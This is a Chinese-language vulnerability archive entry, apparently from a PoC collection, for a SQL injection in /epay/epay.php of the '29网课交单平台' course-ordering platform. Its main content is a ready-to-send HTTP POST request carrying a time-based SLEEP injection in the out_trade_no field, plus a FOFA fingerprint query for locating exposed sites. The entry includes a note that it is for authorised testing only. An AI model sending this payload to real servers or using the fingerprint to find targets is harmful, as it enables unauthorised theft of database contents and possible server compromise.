---
title: 29网课交单平台epay.php存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 网课交单平台
published: '2024-06-07'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7249.html
biupoc_url: https://poc.biu.life/ti/-AgIfN7MDKcAzlWioWjycQOOtxwewtWVDW56pEVv65hBh85EPZHHibaxEWa_pqXg9GTLQiVsFdkRzWoCgijCJiwu66h1mhP5SgInIg
references:
- https://www.ddpoc.com/DVB-2024-7249.html
---

# 29网课交单平台epay.php存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-AgIfN7MDKcAzlWioWjycQOOtxwewtWVDW56pEVv65hBh85EPZHHibaxEWa_pqXg9GTLQiVsFdkRzWoCgijCJiwu66h1mhP5SgInIg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：网课交单平台
- **收录日期**：2024-06-07
- **PoC 状态**：Public

## 描述

29网课交单平台是一款和发卡网对接的网课代学平台，拥有聚合支付，论文编辑等功能，其后台的可用性及可靠性得到了使用者的认可。29网课交单平台存在SQL注入漏洞，攻击者可获取数据库敏感信息

## PoC

```http
## 29网课交单平台epay.php存在SQL注入漏洞



29网课交单平台 /epay/epay.php接口处存在SQL注入漏洞，未经授权攻击者可通过该漏洞获取数据库敏感信息，进一步利用可获取服务器权限，导致网站处于极度不安全状态。



## fofa



```

body="你在看什么呢？我写的代码好看吗"

```



## poc



```

POST /epay/epay.php HTTP/1.1

Host: your-ip

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9,ru;q=0.8,en;q=0.7

Content-Type: application/x-www-form-urlencoded

Connection: close

 

out_trade_no=' AND (SELECT 8078 FROM (SELECT(SLEEP(5)))eEcA) AND 'aEmC'='aEmC

```



![image-20240610144912193](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202406101449253.png)
```

独立文件：[`pocs/2024/2024_29网课交单平台epay-php存在sql注入漏洞.http`](../../pocs/2024/2024_29网课交单平台epay-php存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7249.html
